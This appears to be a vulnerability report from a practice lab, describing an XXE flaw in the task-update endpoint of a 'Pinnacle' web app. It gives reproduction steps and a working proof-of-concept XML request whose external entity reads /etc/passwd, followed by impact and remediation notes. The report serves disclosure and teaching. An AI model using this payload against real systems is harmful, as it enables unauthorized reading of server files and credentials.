## Title
Pinnacle - XML External Entity (XXE) Injection and Local File Read in Task Update (`POST /index.php`)

## Description
**Affected URL:** https://auth-api.pwnedbox.site/index.php

An XML External Entity (XXE) injection vulnerability exists in the task update endpoint (`POST /index.php`) on `auth-api.pwnedbox.site`. When updating a task's status or assignee, the backend accepts `application/xml` requests and parses the `<task_update>` XML payload with external entity resolution enabled, reflecting the evaluated `<task>` element back inside the JSON response (`detail`). Because DTD declarations and external entities are not disabled, an attacker can define a `SYSTEM` entity referencing local server files (`file:///etc/passwd`) to read sensitive files directly from the host filesystem.

## Steps to Reproduce
1. Log in to `https://auth-api.pwnedbox.site/index.php` (`Alex Chen`, Manager) and update a task under **Recent Tasks** (e.g., marking a task as completed) to capture the `POST /index.php` `application/xml` request in Burp Suite.
2. Send the captured request to Burp Repeater and add a `DOCTYPE` declaration defining an external `SYSTEM` entity pointing to `file:///etc/passwd`, referencing `&payload;` inside the `<task>` XML element.
3. Send the modified request and inspect the `HTTP/2 200 OK` JSON response to view the full contents of `/etc/passwd` reflected inside the `detail` string (`Task "..." marked as completed (assignee: Sarah Kim)`).

## POC (Proof of Concept)
**Target Endpoint:** `https://auth-api.pwnedbox.site/index.php`

**HTTP Request:**
```http
POST /index.php HTTP/2
Host: auth-api.pwnedbox.site
Cookie: PHPSESSID=f5002d03c56b20db20f3ea6bd61e3d0f
Content-Type: application/xml
Content-Length: 220

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
<task_update>
  <task>&payload;</task>
  <status>completed</status>
  <assignee>Sarah Kim</assignee>
</task_update>
```

**HTTP Response Snippet:**
```json
{
  "status": "ok",
  "message": "Task updated",
  "detail": "Task \"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n...\" marked as completed (assignee: Sarah Kim)"
}
```

**Visual Evidence:**
- Pinnacle dashboard (`auth-api.pwnedbox.site/index.php`) displaying active projects and **Recent Tasks**.
  <img width="1907" height="843" alt="image" src="https://github.com/user-attachments/assets/87234692-b876-40f7-819c-8dc279edce3a" /><br><br>

- Burp Suite Repeater sending `POST /index.php` with an external entity (`file:///etc/passwd`) inside `<task_update>` and receiving the contents of `/etc/passwd` reflected in the JSON `detail` field.
  <img width="1023" height="442" alt="image" src="https://github.com/user-attachments/assets/4811b77d-edf9-4ca9-b0d6-27df7b1bd2f1" /><br>

## Impact
Because the XML parser resolves arbitrary external entities and reflects parsed values in the API response:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive local files from the server filesystem, including `/etc/passwd`, application source code, database credentials, and environment configuration files.
- **Server-Side Request Forgery (SSRF):** Attackers can force the server to issue outbound HTTP/HTTPS requests to internal network services and cloud metadata endpoints.

## Remediation
1. **Disable External Entities and DTDs:** Configure the server-side XML parser to reject `DOCTYPE` declarations and disable external entity loading (e.g., setting `LIBXML_NONET` and disabling external entity resolution in PHP's `DOMDocument` / `SimpleXML` before parsing untrusted XML payloads).
2. **Adopt Safer Data Formats:** Use JSON (`application/json`) instead of XML for task update API calls where XML document features are not required.
